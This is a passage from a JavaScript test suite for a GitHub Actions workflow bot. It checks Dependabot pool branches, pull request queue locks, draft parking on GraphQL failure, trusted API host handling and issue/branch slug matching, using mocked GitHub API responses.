        devBranch: "dev",
        hotfixBranch: "hotfix",
      }),
    /protected branches/
  );
  assert.throws(
    () =>
      validateDependabotPoolBranch("chore/dev/pool", {
        mainBranch: "main",
        devBranch: "chore/dev",
        hotfixBranch: "hotfix",
      }),
    /protected branches/
  );
  assert.throws(
    () =>
      validateDependabotPoolBranch("chore/pool", {
        mainBranch: "main",
        devBranch: "chore/pool/dev",
        hotfixBranch: "hotfix",
      }),
    /protected branches/
  );

  // codeql-action group without explicit minor/patch range must NOT be assumed safe.
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: "chore: bump the codeql-action group with 2 updates",
      headRef: "dependabot/github_actions/codeql-action-abc123",
    }),
    false
  );
  // Explicit minor/patch version range on codeql-action still passes via rangeRe.
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: "chore: bump github/codeql-action from 3.28.1 to 3.28.2",
      headRef: "dependabot/github_actions/github/codeql-action-3.28.2",
    }),
    true
  );
  // Grouped PRs without explicit minor/patch SemVer ranges in body fail closed.
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: "chore: bump the github-actions group with 2 updates",
      headRef: "dependabot/github_actions/github-actions-abc123",
    }),
    false
  );
  // Grouped PRs with explicit minor/patch Updates lines in body pass.
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: "chore: bump the github-actions group with 2 updates",
      headRef: "dependabot/github_actions/github-actions-abc123",
      body: "Updates actions/setup-node from 4.1.0 to 4.2.0\nUpdates actions/cache from 4.0.0 to 4.0.2",
    }),
    true
  );
  // Grouped PRs whose body contains a major bump (or major-only v4 -> v5 or 0.x minor bump) fail closed.
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: "chore: bump the github-actions group with 2 updates",
      headRef: "dependabot/github_actions/github-actions-abc123",
      body: "Updates actions/setup-node from 4.1.0 to 4.2.0\nUpdates actions/checkout from 4.2.0 to 6.0.0",
    }),
    false
  );
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: "chore(deps): bump the npm-minor-and-patch group with 2 updates",
      headRef: "dependabot/npm_and_yarn/npm-minor-and-patch-abc123",
      body: "Updates `zod` from 3.23.0 to 3.23.8.\nUpdates `hono` from 0.1.0 to 0.2.0.",
    }),
    false
  );
});

test("runIssueMode uses configured custom dependabotPoolBranch for recognized pool issue", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runIssueMode } = await import("../action/handlers.mjs");
  const createdRefs = [];
  const botComments = [];
  const mockGh = {
    owner: "eggysh",
    repo: "demo",
    repository: "eggysh/demo",
    repoWebUrl: "https://github.com/eggysh/demo",
    async rest(path, init = {}) {
      if (path === "/repos/eggysh/demo/git/ref/heads/dev") {
        return { ok: true, status: 200, data: { object: { sha: "d".repeat(40) } } };
      }
      if (path === "/repos/eggysh/demo/git/ref/heads/chore/deps-pool") {
        return { ok: false, status: 404, data: null };
      }
      if (init.method === "POST" && path === "/repos/eggysh/demo/git/refs") {
        createdRefs.push(init.body?.ref);
        return { ok: true, status: 201, data: { ref: init.body?.ref } };
      }
      return { ok: true, status: 200, data: [] };
    },
    async graphql(query) {
      if (query.includes("linkedBranches")) {
        return { ok: true, status: 200, data: { node: { linkedBranches: { nodes: [] } } } };
      }
      return {
        ok: true,
        status: 200,
        data: { createLinkedBranch: { linkedBranch: { ref: { name: "chore/deps-pool" } } } },
      };
    },
    async findCommentWithMarker() {
      return null;
    },
    async upsertBotComment(_issueNumber, _marker, body) {
      botComments.push(body);
      return { id: 1 };
    },
  };

  const customPoolCfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      dependabotMode: "branch-pool",
      dependabotPoolBranch: "chore/deps-pool",
    })
  );

  await runIssueMode(
    mockGh,
    {
      action: "opened",
      issue: {
        number: 16,
        node_id: "I_pool_16",
        title: "chore: dependabot",
        body: "Custom pool tracking issue",
        author_association: "OWNER",
        user: { login: "mnrendra" },
      },
      repository: { node_id: "R_demo" },
    },
    customPoolCfg
  );

  assert.equal(botComments.some((b) => b.includes("chore/deps-pool")), true);
  assert.equal(botComments.some((b) => b.includes("chore/dependabot")), false);
  assert.deepEqual(createdRefs, []);
});

test("PR workflows subscribe to ready_for_review/converted_to_draft and enable unmerged close cleanup", () => {
  const repoPrWf = readFileSync(join(ROOT_DIR, ".github", "workflows", "pr.yml"), "utf8");
  const tmplPrWf = readFileSync(join(ROOT_DIR, "templates", "workflows", "pr.yml"), "utf8");

  for (const wf of [repoPrWf, tmplPrWf]) {
    assert.match(wf, /ready_for_review/);
    assert.match(wf, /converted_to_draft/);
  }
  assert.doesNotMatch(repoPrWf, /pull_request\.merged\s*==\s*true/);
  assert.match(repoPrWf, /close-linked-issue:[\s\S]*contents:\s*write/);
});

test("devQueueLock preserves active owner when older Draft PR becomes ready_for_review", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");
  const cfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "ready-only" })
  );

  const pr5Promoted = makeHumanPr(5, "older", { draft: false });
  const pr10Active = makeHumanPr(10, "active", { draft: false });
  const shared = {
    issues: {
      5: { number: 5, title: "feat: older", state: "open", author_association: "OWNER" },
      10: { number: 10, title: "feat: active", state: "open", author_association: "OWNER" },
    },
    commits: {
      5: [{ sha: pr5Promoted.head.sha, commit: { message: "feat: older" }, parents: [{}] }],
      10: [{ sha: pr10Active.head.sha, commit: { message: "feat: active" }, parents: [{}] }],
    },
    fullPrs: { 5: pr5Promoted, 10: pr10Active },
  };

  // Promoting older Draft PR #5 to Ready while #10 owns the queue must queue #5 behind #10.
  const promoteGh = makeQueueMockGh({ openPrs: [pr5Promoted, pr10Active], ...shared });
  await assert.rejects(
    runPrValidateMode(promoteGh, { action: "ready_for_review", pull_request: pr5Promoted }, cfg),
    /locked while Pull Request #10/
  );

  // Active owner #10 keeps passing while #5 is queued behind it.
  const ownerGh = makeQueueMockGh({
    openPrs: [pr5Promoted, pr10Active],
    queuedBehind: { 5: 10 },
    ...shared,
  });
  await runPrValidateMode(ownerGh, { action: "synchronize", pull_request: pr10Active }, cfg);
});

test("retargeted security PR continues pool queue & target validation and draft conversion fails closed with retry", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");

  const poolCfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      dependabotMode: "branch-pool",
      dependabotPoolBranch: "chore/dependabot",
      devQueueLock: "all",
    })
  );

  const activePoolPr = {
    number: 5,
    title: "chore(deps): bump lodash from 4.17.20 to 4.17.21",
    state: "open",
    draft: false,
    base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
    head: {
      ref: "dependabot/npm_and_yarn/lodash-4.17.21",
      sha: "a".repeat(40),
      repo: { full_name: "mnrendra/demo" },
    },
    user: { login: "dependabot[bot]", type: "Bot" },
  };

  let gqlResult = { ok: false, status: 500, data: null, errors: [{ message: "GraphQL unavailable" }] };
  const comments = [];
  const patches = [];
  let priorGuardBody = null;

  const makeMockGh = (openPoolPrs) => ({
    repository: "mnrendra/demo",
    async rest(path, init = {}) {
      const method = init.method || "GET";
      if (method === "GET" && path === "/repos/mnrendra/demo/git/ref/heads/chore/dependabot") {
        return { status: 200, ok: true, data: { object: { sha: "d".repeat(40) } } };
      }
      if (method === "PATCH" && path.startsWith("/repos/mnrendra/demo/pulls/")) {
        patches.push({ path, body: init.body });
        return { status: 200, ok: true, data: {} };
      }
      if (method === "GET" && path.includes("/pulls?state=open&base=chore%2Fdependabot")) {
        return { status: 200, ok: true, data: openPoolPrs };
      }
      if (method === "GET" && path === "/repos/mnrendra/demo/pulls/20/files?per_page=100") {
        return {
          status: 200,
          ok: true,
          data: [{ filename: "pnpm-lock.yaml", status: "modified" }],
        };
      }
      if (method === "GET" && path.includes("/pulls?state=open&base=dev")) {
        return { status: 200, ok: true, data: [] };
      }
      if (method === "GET" && path.includes("/pulls/20/commits")) {
        return {
          status: 200,
          ok: true,
          data: [
            {
              author: { login: "dependabot[bot]", type: "Bot" },
              committer: { login: "web-flow", type: "User" },
              commit: {
                message: "chore(deps): bump tar from 6.1.0 to 6.2.1",
                verification: { verified: true },
              },
            },
          ],
        };
      }
      if (method === "POST" && (path.endsWith("/labels") || path.endsWith("/comments"))) {
        return { status: 201, ok: true, data: {} };
      }
      if (method === "GET" && path.includes("/comments")) {
        return { status: 200, ok: true, data: [] };
      }
      return { status: 404, ok: false, data: null };
    },
    async graphql() {
      return gqlResult;
    },
    async findCommentWithMarker() {
      return priorGuardBody ? { id: 1, body: priorGuardBody } : null;
    },
    async upsertBotComment(prNumber, _marker, body) {
      comments.push({ prNumber, body });
      priorGuardBody = body;
    },
  });

  // 1. Safe minor security PR retargeted from main -> chore/dependabot must still enforce pool queue lock.
  await assert.rejects(
    runPrValidateMode(
      makeMockGh([activePoolPr]),
      {
        action: "opened",
        pull_request: {
          number: 20,
          node_id: "PR_20",
          title: "chore(deps): bump tar from 6.1.0 to 6.2.1",
          state: "open",
          draft: false,
          base: { ref: "main", repo: { full_name: "mnrendra/demo" } },
          head: {
            ref: "dependabot/npm_and_yarn/tar-6.2.1",
            sha: "b".repeat(40),
            repo: { full_name: "mnrendra/demo" },
          },
          user: { login: "dependabot[bot]", type: "Bot" },
        },
      },
      poolCfg
    ),
    /Target branch 'chore\/dependabot' is currently locked while Pull Request #5/
  );
  assert.equal(patches.some((p) => p.path.endsWith("/pulls/20") && p.body?.base === "chore/dependabot"), true);

  // 2. Retargeted security PR that needs draft parking fails closed when convertPullRequestToDraft errors.
  gqlResult = { ok: false, status: 403, data: null, errors: [{ message: "Resource not accessible" }] };
  await assert.rejects(
    runPrValidateMode(
      makeMockGh([]),
      {
        action: "opened",
        pull_request: {
          number: 21,
          node_id: "PR_21",
          title: "chore(deps): bump react from 18.3.1 to 19.0.0",
          state: "open",
          draft: false,
          base: { ref: "main", repo: { full_name: "mnrendra/demo" } },
          head: {
            ref: "dependabot/npm_and_yarn/react-19.0.0",
            sha: "c".repeat(40),
            repo: { full_name: "mnrendra/demo" },
          },
          user: { login: "dependabot[bot]", type: "Bot" },
        },
      },
      poolCfg
    ),
    /Failed to park PR #21 as Draft.*Resource not accessible/
  );

  // 3. Regular major bot PR fails closed on GraphQL draft failure, and retries on synchronize/reopened.
  await assert.rejects(
    runPrValidateMode(
      makeMockGh([]),
      {
        action: "opened",
        pull_request: {
          number: 22,
          node_id: "PR_22",
          title: "chore(deps): bump react from 18.3.1 to 19.0.0",
          state: "open",
          draft: false,
          base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
          head: {
            ref: "dependabot/npm_and_yarn/react-19.0.0",
            sha: "d".repeat(40),
            repo: { full_name: "mnrendra/demo" },
          },
          user: { login: "dependabot[bot]", type: "Bot" },
        },
      },
      poolCfg
    ),
    /Failed to park PR #22 as Draft.*Resource not accessible/
  );

  // Missing node_id also fails closed explicitly.
  await assert.rejects(
    runPrValidateMode(
      makeMockGh([]),
      {
        action: "synchronize",
        pull_request: {
          number: 22,
          title: "chore(deps): bump react from 18.3.1 to 19.0.0",
          state: "open",
          draft: false,
          base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
          head: {
            ref: "dependabot/npm_and_yarn/react-19.0.0",
            sha: "d".repeat(40),
            repo: { full_name: "mnrendra/demo" },
          },
          user: { login: "dependabot[bot]", type: "Bot" },
        },
      },
      poolCfg
    ),
    /missing pull_request\.node_id/
  );

  // Retry on synchronize succeeds once GraphQL recovers and parks PR #22 as Draft.
  gqlResult = {
    ok: true,
    status: 200,
    data: { convertPullRequestToDraft: { pullRequest: { id: "PR_22", isDraft: true } } },
  };
  await runPrValidateMode(
    makeMockGh([]),
    {
      action: "synchronize",
      pull_request: {
        number: 22,
        node_id: "PR_22",
        title: "chore(deps): bump react from 18.3.1 to 19.0.0",
        state: "open",
        draft: false,
        base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
        head: {
          ref: "dependabot/npm_and_yarn/react-19.0.0",
          sha: "d".repeat(40),
          repo: { full_name: "mnrendra/demo" },
        },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    poolCfg
  );
  assert.equal(
    comments.some((c) => c.prNumber === 22 && c.body.includes("Parked in Eggy Virtual Draft Pool")),
    true
  );
});

test("Hardening: canonical IPv6 trusted-api-host, mutual queue cycle tie-break, & promoted bot PR preservation", async () => {
  const { normalizeTrustedHost, validateEndpointUrl } = await import("../action/github.mjs");
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrValidateMode, runPrCloseMode } = await import("../action/handlers.mjs");

  // 1. Expanded IPv6 trusted-api-host canonicalizes to match URL.hostname
  assert.equal(normalizeTrustedHost("fd00:0:0:0:0:0:0:1"), "fd00::1");
  assert.equal(
    validateEndpointUrl("GITHUB_API_URL", "https://[fd00:0:0:0:0:0:0:1]/api/v3", {
      trustedApiHost: "fd00:0:0:0:0:0:0:1",
    }),
    "https://[fd00::1]/api/v3"
  );

  const cfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "ready-only" })
  );

  // 2a. Mutual queue notice cycle (#10 <-> #11) must NOT admit higher PR #11
  const openMutualPrs = [
    {
      number: 10,
      title: "feat: first pr",
      body: "Closes #100",
      draft: false,
      base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
      head: { ref: "feat/first-pr", sha: "a".repeat(40), repo: { full_name: "mnrendra/demo" } },
      user: { login: "mnrendra", type: "User" },
    },
    {
      number: 11,
      title: "feat: second pr",
      body: "Closes #101",
      draft: false,
      base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
      head: { ref: "feat/second-pr", sha: "b".repeat(40), repo: { full_name: "mnrendra/demo" } },
      user: { login: "mnrendra", type: "User" },
    },
  ];
  const makeQueueCycleGh = (guardBodiesByPr) => ({
    repository: "mnrendra/demo",
    rest: async (path) => {
      if (path.includes("/pulls?state=open&base=dev")) {
        return { ok: true, status: 200, data: openMutualPrs };
      }
      if (path.endsWith("/pulls/10")) return { ok: true, status: 200, data: openMutualPrs[0] };
      if (path.endsWith("/pulls/11")) return { ok: true, status: 200, data: openMutualPrs[1] };
      if (path.endsWith("/issues/100")) {
        return {
          ok: true,
          status: 200,
          data: { number: 100, title: "feat: first pr", state: "open", author_association: "OWNER" },
        };
      }
      if (path.endsWith("/issues/101")) {
        return {
          ok: true,
          status: 200,
          data: { number: 101, title: "feat: second pr", state: "open", author_association: "OWNER" },
        };
      }
      return { ok: true, status: 200, data: [] };
    },
    findCommentWithMarker: async (prNum) =>
      guardBodiesByPr[prNum] ? { id: prNum, body: guardBodiesByPr[prNum] } : null,
    upsertBotComment: async (prNum, _marker, body) => {
      guardBodiesByPr[prNum] = body;
      return { ok: true, status: 200 };
    },
    listAllTags: async () => [],
  });

  const mutualNotices = {
    10: "🔒 **Pull Request Queued (`dev`)** — `dev` is currently locked while Pull Request #11 is open.",
    11: "🔒 **Pull Request Queued (`dev`)** — `dev` is currently locked while Pull Request #10 is open.",
  };
  await assert.rejects(
    runPrValidateMode(
      makeQueueCycleGh(mutualNotices),
      { action: "synchronize", pull_request: openMutualPrs[1] },
      cfg
    ),
    /Pull Request #10/
  );
  // Lower PR #10 breaks the cycle and passes admission cleanly
  await runPrValidateMode(
    makeQueueCycleGh(mutualNotices),
    { action: "synchronize", pull_request: openMutualPrs[0] },
    cfg
  );

  // 2b. Reopened-owner case preserved: #10 queued behind #11 while #11 has NO queue notice -> #11 passes
  const reopenedOwnerNotices = {
    10: "🔒 **Pull Request Queued (`dev`)** — `dev` is currently locked while Pull Request #11 is open.",
  };
  await runPrValidateMode(
    makeQueueCycleGh(reopenedOwnerNotices),
    { action: "synchronize", pull_request: openMutualPrs[1] },
    cfg
  );

  // 3. Promoted major Dependabot PR is NOT re-parked back to Draft on synchronize or queue unlock
  const poolCfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      dependabotMode: "branch-pool",
      devQueueLock: "ready-only",
    })
  );
  let draftMutationCalls = 0;
  const promotedMajorPr = {
    number: 35,
    node_id: "PR_35",
    title: "chore(deps): bump next from 15.0.0 to 16.0.0",
    body: "",
    state: "open",
    draft: false,
    base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
    head: {
      ref: "dependabot/npm_and_yarn/next-16.0.0",
      sha: "e".repeat(40),
      repo: { full_name: "mnrendra/demo" },
    },
    user: { login: "dependabot[bot]", type: "Bot" },
  };
  const postedChecks = [];
  const unlockGh = {
    repository: "mnrendra/demo",
    rest: async (path, init = {}) => {
      if (path.includes("/pulls?state=open&base=chore%2Fdependabot")) {
        return { ok: true, status: 200, data: [promotedMajorPr] };
      }
      if (path.endsWith("/pulls/35")) {
        return { ok: true, status: 200, data: promotedMajorPr };
      }
      if (path.endsWith("/check-runs") && init.method === "POST") {
        postedChecks.push(init.body);
        return { ok: true, status: 201, data: { id: 1 } };
      }
      return { ok: true, status: 200, data: [] };
    },
    graphql: async (query) => {
      if (query.includes("convertPullRequestToDraft")) {
        draftMutationCalls += 1;
      }
      return { ok: true, status: 200, data: {} };
    },
    findCommentWithMarker: async (prNum) =>
      prNum === 35
        ? {
            id: 350,
            body: "🔒 **Pull Request Queued (`chore/dependabot`)** — `chore/dependabot` is currently locked while Pull Request #34 is open.",
          }
        : null,
    upsertBotComment: async () => ({ ok: true, status: 200 }),
    listAllTags: async () => [],
  };

  // Direct synchronize after intentional promotion (prior comment is queued notice, not failed-park)
  await runPrValidateMode(
    unlockGh,
    { action: "synchronize", pull_request: promotedMajorPr },
    poolCfg
  );
  assert.equal(draftMutationCalls, 0, "Promoted major bot PR must not be re-parked on synchronize");

  // Queue unlock via closing blocking PR #34 must also validate without re-parking #35
  await runPrCloseMode(
    unlockGh,
    {
      action: "closed",
      pull_request: {
        number: 34,
        merged: true,
        body: "",
        base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "dependabot/npm_and_yarn/zod-3.24.0", repo: { full_name: "mnrendra/demo" } },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    poolCfg
  );
  assert.equal(draftMutationCalls, 0, "Promoted major bot PR must not be re-parked on queue unlock");
  assert.equal(
    postedChecks.some((c) => c.name === "validate" && c.conclusion === "success"),
    true,
    "Queue unlock must post passing validate check for promoted major bot PR"
  );

  // 4. Queue unlock MUST still retry draft parking when prior guard comment has PR_DRAFT_PARK_FAILED_NOTICE
  let retryDraftMutations = 0;
  const retryChecks = [];
  const retryComments = [];
  const failedParkMajorPr = {
    ...promotedMajorPr,
    number: 36,
    node_id: "PR_36",
  };
  let retryGqlOk = false;
  const failedParkUnlockGh = {
    repository: "mnrendra/demo",
    rest: async (path, init = {}) => {
      if (path.includes("/pulls?state=open&base=chore%2Fdependabot")) {
        return { ok: true, status: 200, data: [failedParkMajorPr] };
      }
      if (path.endsWith("/pulls/36")) {
        return { ok: true, status: 200, data: failedParkMajorPr };
      }
      if (path.endsWith("/check-runs") && init.method === "POST") {
        retryChecks.push(init.body);
        return { ok: true, status: 201, data: { id: 2 } };
      }
      return { ok: true, status: 200, data: [] };
    },
    graphql: async (query) => {
      if (query.includes("convertPullRequestToDraft")) {
        retryDraftMutations += 1;
        return retryGqlOk
          ? { ok: true, status: 200, data: { convertPullRequestToDraft: { pullRequest: { id: "PR_36", isDraft: true } } } }
          : { ok: false, status: 403, errors: [{ message: "Still blocked" }] };
      }
      return { ok: true, status: 200, data: {} };
    },
    findCommentWithMarker: async (prNum) =>
      prNum === 36
        ? {
            id: 360,
            body: "⛔ **Failed to Park Dependabot PR as Draft (`chore/dependabot`)**\n\n- Initial parking failed.",
          }
        : null,
    upsertBotComment: async (_prNum, _marker, body) => {
      retryComments.push(body);
      return { ok: true, status: 200 };
    },
    listAllTags: async () => [],
  };

  // When GraphQL still fails during queue unlock, parking is retried and fails closed (failure check posted)
  await runPrCloseMode(
    failedParkUnlockGh,
    {
      action: "closed",
      pull_request: {
        number: 34,
        merged: true,
        body: "",
        base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "dependabot/npm_and_yarn/zod-3.24.0", repo: { full_name: "mnrendra/demo" } },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    poolCfg
  );
  assert.equal(retryDraftMutations, 1, "Queue unlock must retry failed draft parking");
  assert.equal(
    retryChecks.some((c) => c.name === "validate" && c.conclusion === "failure"),
    true,
    "Failed draft parking retry on queue unlock must post failure check, not success"
  );
  assert.equal(
    retryComments.some((b) => b.includes("Failed to Park Dependabot PR as Draft")),
    true,
    "Failed draft parking retry must preserve failure marker"
  );

  // When GraphQL recovers during queue unlock, PR #36 is parked cleanly as Draft AND the loop
  // continues to unlock and revalidate the next Ready minor bot PR (#37) behind it!
  const readyMinorPr = {
    ...promotedMajorPr,
    number: 37,
    node_id: "PR_37",
    title: "chore(deps): bump vitest from 2.1.0 to 2.1.2",
    head: {
      ref: "dependabot/npm_and_yarn/vitest-2.1.2",
      sha: "7".repeat(40),
      repo: { full_name: "mnrendra/demo" },
    },
  };
  let pr36Parked = false;
  const multiQueueChecks = [];
  const multiQueueGh = {
    repository: "mnrendra/demo",
    rest: async (path, init = {}) => {
      if (path.includes("/pulls?state=open&base=chore%2Fdependabot")) {
        return {
          ok: true,
          status: 200,
          data: [
            { ...failedParkMajorPr, draft: pr36Parked },
            readyMinorPr,
          ],
        };
      }
      if (path.endsWith("/pulls/36")) {
        return { ok: true, status: 200, data: { ...failedParkMajorPr, draft: pr36Parked } };
      }
      if (path.endsWith("/pulls/37")) {
        return { ok: true, status: 200, data: readyMinorPr };
      }
      if (path === "/repos/mnrendra/demo/pulls/37/files?per_page=100") {
        return {
          ok: true,
          status: 200,
          data: [{ filename: "pnpm-lock.yaml", status: "modified" }],
        };
      }
      if (path === "/repos/mnrendra/demo/pulls/37/commits?per_page=100") {
        return {
          ok: true,
          status: 200,
          data: [
            {
              author: { login: "dependabot[bot]", type: "Bot" },
              committer: { login: "web-flow", type: "User" },
              commit: {
                message: "chore(deps): bump vitest from 2.1.0 to 2.1.2",
                verification: { verified: true },
              },
            },
          ],
        };
      }
      if (path.endsWith("/check-runs") && init.method === "POST") {
        multiQueueChecks.push(init.body);
        return { ok: true, status: 201, data: { id: 3 } };
      }
      return { ok: true, status: 200, data: [] };
    },
    graphql: async (query) => {
      if (query.includes("convertPullRequestToDraft")) {
        retryDraftMutations += 1;
        pr36Parked = true;
        return {
          ok: true,
          status: 200,
          data: { convertPullRequestToDraft: { pullRequest: { id: "PR_36", isDraft: true } } },
        };
      }
      return { ok: true, status: 200, data: {} };
    },
    findCommentWithMarker: async (prNum) =>
      prNum === 36 && !pr36Parked
        ? {
            id: 360,
            body: "⛔ **Failed to Park Dependabot PR as Draft (`chore/dependabot`)**\n\n- Initial parking failed.",
          }
        : null,
    upsertBotComment: async (_prNum, _marker, body) => {
      retryComments.push(body);
      return { ok: true, status: 200 };
    },
    listAllTags: async () => [],
  };

  await runPrCloseMode(
    multiQueueGh,
    {
      action: "closed",
      pull_request: {
        number: 34,
        merged: true,
        body: "",
        base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "dependabot/npm_and_yarn/zod-3.24.0", repo: { full_name: "mnrendra/demo" } },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    poolCfg
  );
  assert.equal(retryDraftMutations, 2);
  assert.equal(pr36Parked, true, "PR #36 must be parked as Draft on recovered retry");
  assert.equal(
    retryComments.some((b) => b.includes("Parked in Eggy Virtual Draft Pool")),
    true,
    "Recovered draft parking on queue unlock must park PR #36 as Draft"
  );
  assert.equal(
    multiQueueChecks.some(
      (c) => c.name === "validate" && c.conclusion === "success" && c.head_sha === "7".repeat(40)
    ),
    true,
    "Queue unlock must continue past newly-parked PR #36 and revalidate Ready minor PR #37"
  );
});

test("validatePullRequest enforces 1:1 Issue/PR title <-> branch slug and runIssueMode reuses existing valid remote marker branch", async () => {
  const { resolveRepoEggyConfig, validatePullRequest } = await import("../action/gitops.mjs");
  const { runIssueMode } = await import("../action/handlers.mjs");
  const mismatch = validatePullRequest({
    prTitle: "perf: eliminate blocking GitHub fetch waterfall on dashboard load",
    prBody: "issues:\n- perf: eliminate blocking GitHub fetch waterfall on dashboard load (#26)",
    baseRef: "dev",
    headRef: "perf/fast-github-dashboard-load",
    linkedIssues: [
      {
        number: 26,
        title: "perf: eliminate blocking GitHub fetch waterfall on dashboard load",
        state: "open",
        isPullRequest: false,
      },
    ],
  });
  assert.equal(mismatch.ok, false);
  assert.match(mismatch.errors.join("\n"), /must match Issue\/Pull Request title .* 1:1/);

  const exact = validatePullRequest({
    prTitle: "perf: fast github dashboard load",
    prBody: "issues:\n- perf: fast github dashboard load (#26)",
    baseRef: "dev",
    headRef: "perf/fast-github-dashboard-load",
    linkedIssues: [
      {
        number: 26,
        title: "perf: fast github dashboard load",
        state: "open",
        isPullRequest: false,
      },
    ],
  });
  assert.equal(exact.ok, true, exact.errors.join("; "));

  const forkSyncBypass = validatePullRequest({
    prTitle: "chore: update docs",
    prBody: "issues:\n- chore: update docs (#99)",
    baseRef: "dev",
    headRef: "chore/sync-unrelated",
    isSameRepo: false,
    linkedIssues: [
      {
        number: 99,
        title: "chore: update docs",
        state: "open",
        isPullRequest: false,
      },
    ],
  });
  assert.equal(forkSyncBypass.ok, false, "Fork PR with chore/sync-* head must not bypass 1:1 slug check");

  // 1) Exact or issue-suffix matching existing branch marker reuses the branch without creating an orphan.
  let createdBranchCount = 0;
  const issueComments = [];
  const cfg = resolveRepoEggyConfig(JSON.stringify({ mainBranch: "main", devBranch: "dev" }));
  const markerGh = {
    repository: "mnrendra/demo",
    owner: "mnrendra",
    repo: "demo",
    rest: async (path, opts) => {
      const method = (opts?.method || "GET").toUpperCase();
      if (method === "GET" && path.endsWith("/git/ref/heads/perf/fast-github-dashboard-load-26")) {
        return { ok: true, status: 200, data: { object: { sha: "a".repeat(40) } } };
      }
      if (method === "GET" && path.endsWith("/git/ref/heads/dev")) {
        return { ok: true, status: 200, data: { object: { sha: "a".repeat(40) } } };
      }
      if (method === "POST" && path.endsWith("/git/refs")) {
        createdBranchCount += 1;
        return { ok: true, status: 201, data: {} };
      }
      return { ok: true, status: 200, data: [] };
    },
    graphql: async () => ({ ok: true, status: 200, data: {} }),
    findCommentWithMarker: async () => null,
    upsertBotComment: async (_n, _m, body) => {
      issueComments.push(body);
      return { ok: true, status: 200 };
    },
    listAllTags: async () => [],
  };

  await runIssueMode(
    markerGh,
    {
      action: "opened",
      repository: { node_id: "R_1" },
      issue: {
        number: 26,
        node_id: "I_26",
        title: "perf: fast github dashboard load",
        body: "Summary\n\n<!-- eggy-existing-branch: perf/fast-github-dashboard-load-26 -->",
        author_association: "OWNER",
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfg
  );

  assert.equal(createdBranchCount, 0, "Must reuse 1:1 issue-suffix remote branch from marker without creating orphan");
  assert.ok(
    issueComments.some((c) => c.includes("perf/fast-github-dashboard-load-26")),
    "Issue comment must reference reused 1:1 existing branch"
  );

  // 2) Incompatible existing branch marker (mismatched slug) must NOT be reused as ready; must provision 1:1 branch + rename guidance.
  const mismatchCreatedRefs = [];
  const mismatchComments = [];
  const mismatchGh = {
    ...markerGh,
    rest: async (path, opts) => {
      const method = (opts?.method || "GET").toUpperCase();
      if (method === "GET" && path.endsWith("/git/ref/heads/dev")) {
        return { ok: true, status: 200, data: { object: { sha: "a".repeat(40) } } };
      }
      if (method === "GET" && path.includes("/git/ref/heads/perf/")) {
        return { ok: false, status: 404, data: {} };
      }
      if (method === "POST" && path.endsWith("/git/refs")) {
        mismatchCreatedRefs.push(opts?.body?.ref);
        return { ok: true, status: 201, data: {} };
      }
      return { ok: true, status: 200, data: [] };
    },
    upsertBotComment: async (_n, _m, body) => {
      mismatchComments.push(body);
      return { ok: true, status: 200 };
    },
  };
  await runIssueMode(
    mismatchGh,
    {
      action: "opened",
      repository: { node_id: "R_1" },
      issue: {
        number: 27,
        node_id: "I_27",
        title: "perf: eliminate blocking GitHub fetch waterfall on dashboard load",
        body: "Summary\n\n<!-- eggy-existing-branch: perf/fast-github-dashboard-load -->",
        author_association: "OWNER",
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfg
  );
  assert.equal(mismatchCreatedRefs.length, 1, "Must provision 1:1 branch when marker branch is incompatible");
  assert.ok(
    mismatchComments.some(
      (c) =>
        c.includes("git fetch origin && git branch -m perf/fast-github-dashboard-load") &&
        c.includes("git rebase origin/")
    ),
    "Issue comment must include fetch, rename, and rebase instructions for incompatible branch"
  );
});

test("clampPreReleaseDevGitopsConfig rejects unclaimed eggysh-rc[bot] while trusting the 5 active Eggy stage bots", async () => {
  const { resolveRepoEggyConfig, clampPreReleaseDevGitopsConfig } = await import("../action/gitops.mjs");
  const rawCfg = resolveRepoEggyConfig(
    JSON.stringify({
      devAllowedBots: [
        "eggysh[bot]:chore/sync-",
        "eggysh-hot[bot]:chore/sync-",
        "eggysh-stg[bot]:chore/sync-",
        "eggysh-dev[bot]:chore/sync-",
        "eggysh-local[bot]:chore/sync-",
        "eggysh-rc[bot]:chore/sync-",
      ],
    })
  );
  const clamped = clampPreReleaseDevGitopsConfig(rawCfg);
  const devActors = new Set(
    (clamped.branchMatrix.targets.get("dev")?.allowedBots || []).map((b) => String(b.actor).toLowerCase())
  );
  assert.equal(devActors.has("eggysh-rc[bot]"), false);
  for (const bot of [
    "eggysh[bot]",
